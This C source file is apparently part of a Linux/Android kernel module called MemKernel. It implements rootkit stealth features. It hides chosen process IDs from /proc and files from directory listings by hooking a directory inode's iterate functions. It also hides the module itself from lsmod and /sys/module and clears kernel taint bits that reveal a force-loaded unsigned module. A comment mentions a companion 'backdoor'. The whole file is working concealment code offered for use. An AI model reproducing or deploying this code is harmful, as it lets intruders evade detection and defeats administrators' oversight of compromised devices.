// Directory-listing hiding for the MemKernel module: hide a pid from /proc and hide a file name from
// its directory, by wrapping the directory inode's iterate/iterate_shared and filtering out entries.
//
// This hides from enumeration (readdir) only, which is what ls, ps and /proc scanners use; a direct
// open of a known path (e.g. /proc/<pid>) is not blocked. Everything is restored on module unload.

#include "hide.h"
#include "ksyms.h"

#include <linux/fs.h>
#include <linux/namei.h>
#include <linux/dcache.h>
#include <linux/slab.h>
#include <linux/string.h>
#include <linux/spinlock.h>
#include <linux/path.h>
#include <linux/module.h>
#include <linux/list.h>
#include <linux/kobject.h>
#include <linux/printk.h>

#define HIDE_MAX_NAMES 8
#define HIDE_MAX_HOOKS 4
#define HIDE_NAME_LEN  128

struct hidden_name {
	bool used;
	char name[HIDE_NAME_LEN];
};

struct dir_hook {
	bool used;
	struct path path;                       /* holds a reference so the inode stays alive */
	struct inode *inode;
	const struct file_operations *orig;     /* the inode's original fops */
	struct file_operations *copy;           /* our editable copy, installed on the inode */
};

static struct hidden_name hidden_names[HIDE_MAX_NAMES];
static struct dir_hook dir_hooks[HIDE_MAX_HOOKS];
static DEFINE_SPINLOCK(hide_lock);

/* A dir_context whose actor drops hidden entries, chaining to the caller's real actor. */
struct filter_ctx {
	struct dir_context ctx;
	struct dir_context *orig;
};

static bool name_is_hidden(const char *name, int len)
{
	int i;
	bool hit = false;
	unsigned long flags;

	if (len <= 0 || len >= HIDE_NAME_LEN)
		return false;
	spin_lock_irqsave(&hide_lock, flags);
	for (i = 0; i < HIDE_MAX_NAMES; i++) {
		if (hidden_names[i].used && (int)strlen(hidden_names[i].name) == len &&
		    strncmp(hidden_names[i].name, name, len) == 0) {
			hit = true;
			break;
		}
	}
	spin_unlock_irqrestore(&hide_lock, flags);
	return hit;
}

static int filter_actor(struct dir_context *ctx, const char *name, int namlen,
			loff_t offset, u64 ino, unsigned int d_type)
{
	struct filter_ctx *f = container_of(ctx, struct filter_ctx, ctx);

	if (name_is_hidden(name, namlen))
		return 0; /* skip this entry, keep iterating */
	return f->orig->actor(f->orig, name, namlen, offset, ino, d_type);
}

/* Find the hook whose inode owns this open file, so we can call its original fops. */
static const struct file_operations *orig_fops_of(struct file *file)
{
	struct inode *inode = file_inode(file);
	const struct file_operations *orig = NULL;
	unsigned long flags;
	int i;

	spin_lock_irqsave(&hide_lock, flags);
	for (i = 0; i < HIDE_MAX_HOOKS; i++) {
		if (dir_hooks[i].used && dir_hooks[i].inode == inode) {
			orig = dir_hooks[i].orig;
			break;
		}
	}
	spin_unlock_irqrestore(&hide_lock, flags);
	return orig;
}

static int hooked_iterate_shared(struct file *file, struct dir_context *ctx)
{
	const struct file_operations *orig = orig_fops_of(file);
	struct filter_ctx f = { .ctx = { .actor = filter_actor, .pos = ctx->pos }, .orig = ctx };
	int ret;

	if (!orig || !orig->iterate_shared)
		return -ENOTDIR;
	ret = orig->iterate_shared(file, &f.ctx);
	ctx->pos = f.ctx.pos;
	return ret;
}

static int hooked_iterate(struct file *file, struct dir_context *ctx)
{
	const struct file_operations *orig = orig_fops_of(file);
	struct filter_ctx f = { .ctx = { .actor = filter_actor, .pos = ctx->pos }, .orig = ctx };
	int ret;

	if (!orig || !orig->iterate)
		return -ENOTDIR;
	ret = orig->iterate(file, &f.ctx);
	ctx->pos = f.ctx.pos;
	return ret;
}

/* Install (or find) a readdir hook on the directory at `dirpath`. Caller holds hide_lock off. */
static int hook_directory(const char *dirpath)
{
	struct path p;
	struct inode *inode;
	struct file_operations *copy;
	unsigned long flags;
	int i, slot = -1;
	int err;

	err = kern_path(dirpath, LOOKUP_DIRECTORY | LOOKUP_FOLLOW, &p);
	if (err)
		return err;
	inode = d_inode(p.dentry);

	spin_lock_irqsave(&hide_lock, flags);
	for (i = 0; i < HIDE_MAX_HOOKS; i++) {
		if (dir_hooks[i].used && dir_hooks[i].inode == inode) {
			spin_unlock_irqrestore(&hide_lock, flags);
			path_put(&p); /* already hooked */
			return 0;
		}
		if (slot < 0 && !dir_hooks[i].used)
			slot = i;
	}
	spin_unlock_irqrestore(&hide_lock, flags);

	if (slot < 0) {
		path_put(&p);
		return -ENOSPC;
	}

	copy = kmalloc(sizeof(*copy), GFP_KERNEL);
	if (!copy) {
		path_put(&p);
		return -ENOMEM;
	}
	memcpy(copy, inode->i_fop, sizeof(*copy));
	if (inode->i_fop->iterate_shared)
		copy->iterate_shared = hooked_iterate_shared;
	if (inode->i_fop->iterate)
		copy->iterate = hooked_iterate;

	spin_lock_irqsave(&hide_lock, flags);
	/* Re-check the slot under the lock in case of a race. */
	if (dir_hooks[slot].used) {
		spin_unlock_irqrestore(&hide_lock, flags);
		kfree(copy);
		path_put(&p);
		return -EAGAIN;
	}
	dir_hooks[slot].path = p;
	dir_hooks[slot].inode = inode;
	dir_hooks[slot].orig = inode->i_fop;
	dir_hooks[slot].copy = copy;
	dir_hooks[slot].used = true;
	smp_wmb();
	inode->i_fop = copy; /* publish the wrapper */
	spin_unlock_irqrestore(&hide_lock, flags);
	return 0;
}

static int add_hidden_name(const char *name)
{
	unsigned long flags;
	int i, slot = -1;

	if (!name[0] || strlen(name) >= HIDE_NAME_LEN)
		return -EINVAL;
	spin_lock_irqsave(&hide_lock, flags);
	for (i = 0; i < HIDE_MAX_NAMES; i++) {
		if (hidden_names[i].used && strcmp(hidden_names[i].name, name) == 0) {
			spin_unlock_irqrestore(&hide_lock, flags);
			return 0; /* already hidden */
		}
		if (slot < 0 && !hidden_names[i].used)
			slot = i;
	}
	if (slot < 0) {
		spin_unlock_irqrestore(&hide_lock, flags);
		return -ENOSPC;
	}
	strscpy(hidden_names[slot].name, name, HIDE_NAME_LEN);
	hidden_names[slot].used = true;
	spin_unlock_irqrestore(&hide_lock, flags);
	return 0;
}

static void del_hidden_name(const char *name)
{
	unsigned long flags;
	int i;

	spin_lock_irqsave(&hide_lock, flags);
	for (i = 0; i < HIDE_MAX_NAMES; i++) {
		if (hidden_names[i].used && strcmp(hidden_names[i].name, name) == 0) {
			hidden_names[i].used = false;
			hidden_names[i].name[0] = '\0';
		}
	}
	spin_unlock_irqrestore(&hide_lock, flags);
}

int memk_hide_process(pid_t pid, int enable)
{
	char name[HIDE_NAME_LEN];

	if (pid <= 0)
		return -EINVAL;
	snprintf(name, sizeof(name), "%d", pid);
	if (!enable) {
		del_hidden_name(name);
		return 0;
	}
	/* Hook /proc first; if that fails there is no point adding the rule. */
	{
		int err = hook_directory("/proc");
		if (err)
			return err;
	}
	return add_hidden_name(name);
}

int memk_hide_file(const char *path, int enable)
{
	char dir[HIDE_NAME_LEN * 2];
	const char *base;
	size_t dirlen;
	int err;

	base = strrchr(path, '/');
	if (!base || base[1] == '\0')
		return -EINVAL; /* need an absolute path with a real basename */
	dirlen = (size_t)(base - path);
	if (dirlen >= sizeof(dir))
		return -ENAMETOOLONG;
	if (dirlen == 0) {
		/* file directly under root, e.g. "/foo" -> dir "/" */
		dir[0] = '/';
		dir[1] = '\0';
	} else {
		memcpy(dir, path, dirlen);
		dir[dirlen] = '\0';
	}
	base++; /* skip '/' */
	if (strlen(base) >= HIDE_NAME_LEN)
		return -ENAMETOOLONG;

	if (!enable) {
		del_hidden_name(base);
		return 0;
	}
	err = hook_directory(dir);
	if (err)
		return err;
	return add_hidden_name(base);
}

/* --- Module self-hiding: drop dogi_memk from /proc/modules (lsmod), from /sys/module, and clear the
 * taint bits that force-loading an unsigned out-of-tree module sets. Reversible so a clean shutdown can
 * still rmmod; a crash while hidden means a reboot is needed, which is fine (the module is reloaded each
 * boot anyway). The module list has no exported lock here, so this races a concurrent (un)load, which on
 * a phone running one tool does not happen. --- */

static bool mod_list_hidden;
static struct list_head *mod_list_prev;
static bool mod_kobj_hidden;
static struct kobject *mod_kobj_parent;

static void clear_taint(void)
{
	unsigned long slide = (unsigned long)&printk - KSYM_PRINTK_LINK;
	unsigned long addr = KSYM_TAINTED_MASK_LINK + slide;

	if (addr < 0xffffff0000000000UL) /* same guard as backdoor's is_kernel_ptr */
		return;
	/* tainted_mask lives in .bss (writable), so no RO alias is needed.
	 * Bits: 1 TAINT_FORCED_MODULE, 12 TAINT_OUT_OF_TREE, 13 TAINT_UNSIGNED_MODULE. */
	*(volatile unsigned long *)addr &= ~((1UL << 1) | (1UL << 12) | (1UL << 13));
}

int memk_hide_module(int enable)
{
	if (enable) {
		if (!mod_list_hidden) {
			mod_list_prev = THIS_MODULE->list.prev;
			list_del(&THIS_MODULE->list);
			mod_list_hidden = true;
		}
		if (!mod_kobj_hidden) {
			mod_kobj_parent = THIS_MODULE->mkobj.kobj.parent;
			kobject_del(&THIS_MODULE->mkobj.kobj);
			mod_kobj_hidden = true;
		}
		clear_taint();
	} else {
		if (mod_list_hidden) {
			list_add(&THIS_MODULE->list, mod_list_prev);
			mod_list_hidden = false;
		}
		if (mod_kobj_hidden) {
			kobject_add(&THIS_MODULE->mkobj.kobj, mod_kobj_parent, "%s", THIS_MODULE->name);
			mod_kobj_hidden = false;
		}
	}
	return 0;
}

void memk_hide_cleanup(void)
{
	unsigned long flags;
	int i;
	struct dir_hook taken[HIDE_MAX_HOOKS];

	memk_hide_module(0); /* must be back in the module list before the module can be removed */

	spin_lock_irqsave(&hide_lock, flags);
	for (i = 0; i < HIDE_MAX_NAMES; i++) {
		hidden_names[i].used = false;
		hidden_names[i].name[0] = '\0';
	}
	for (i = 0; i < HIDE_MAX_HOOKS; i++) {
		taken[i] = dir_hooks[i];
		if (dir_hooks[i].used) {
			dir_hooks[i].inode->i_fop = dir_hooks[i].orig; /* restore first */
			dir_hooks[i].used = false;
		}
	}
	spin_unlock_irqrestore(&hide_lock, flags);

	/* Give any in-flight readdir that already entered the wrapper a chance to finish before
	 * the copies are freed. Not a hard guarantee, but the window is tiny and this runs only
	 * on unload. */
	synchronize_sched();
	for (i = 0; i < HIDE_MAX_HOOKS; i++) {
		if (taken[i].used) {
			kfree(taken[i].copy);
			path_put(&taken[i].path);
		}
	}
}
